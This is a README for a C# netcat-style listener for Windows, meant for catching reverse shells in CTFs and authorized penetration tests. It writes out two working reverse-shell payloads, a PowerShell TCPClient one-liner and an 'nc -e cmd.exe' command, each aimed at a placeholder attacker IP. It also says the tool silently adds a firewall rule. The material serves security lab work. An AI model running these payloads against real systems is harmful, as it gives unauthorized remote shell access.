# nc-x4n

A lightweight C# reimplementation of a netcat listener for Windows, designed for catching reverse shells during CTF competitions and authorized penetration tests.

> **Legal Notice:** This tool is intended exclusively for use in legal contexts — CTF competitions, authorized penetration tests, and security lab environments (e.g. Hack The Box, TryHackMe, OSCP/CAPE labs). Do not use this tool against systems you do not own or have explicit written permission to test.

---

## What it does

`nc-x4n.exe` opens a TCP listener on all network interfaces (`0.0.0.0`) and waits for an incoming connection. Once a reverse shell connects, it bridges the session bidirectionally:

- Data received from the remote shell is printed to your terminal (stdout)
- Everything you type in your terminal is sent to the remote shell (stdin)

On first run with admin privileges, the tool silently adds a Windows Firewall inbound rule so no dialog box appears.

---

## Usage

```
nc-x4n.exe -nlvp <port>
```

| Flag | Meaning |
|------|---------|
| `-n` | No DNS resolution (accepted, no effect — for nc compatibility) |
| `-l` | Listen mode (accepted, no effect — always listens) |
| `-v` | Verbose (accepted, no effect) |
| `-p` | **Required.** Port number to listen on |

### Example

Start the listener on port 4444:
```
nc-x4n.exe -nlvp 4444
```

On the target machine, trigger a reverse shell pointing back to your IP on port 4444. Example payloads:

**PowerShell:**
```powershell
$c=New-Object Net.Sockets.TCPClient("YOUR_IP",4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$rb=[Text.Encoding]::ASCII.GetBytes($r);$s.Write($rb,0,$rb.Length);$s.Flush()};$c.Close()
```

**CMD / nc:**
```
nc YOUR_IP 4444 -e cmd.exe
```

---

## Build from source

Requires [.NET SDK 9+](https://dotnet.microsoft.com/download)

```
dotnet publish -c Release -r win-x64 --self-contained true /p:PublishSingleFile=true
```

The resulting single-file executable will be in `bin\Release\net9.0\win-x64\publish\`.

---

## Notes

- Accepts only **one connection** per run. Restart the tool for each new session.
- The firewall rule is added silently via `netsh` — requires admin rights. Without admin, the tool still works but Windows may show a firewall dialog on first use.
- Output is raw bytes — works with both cmd.exe and PowerShell reverse shells.
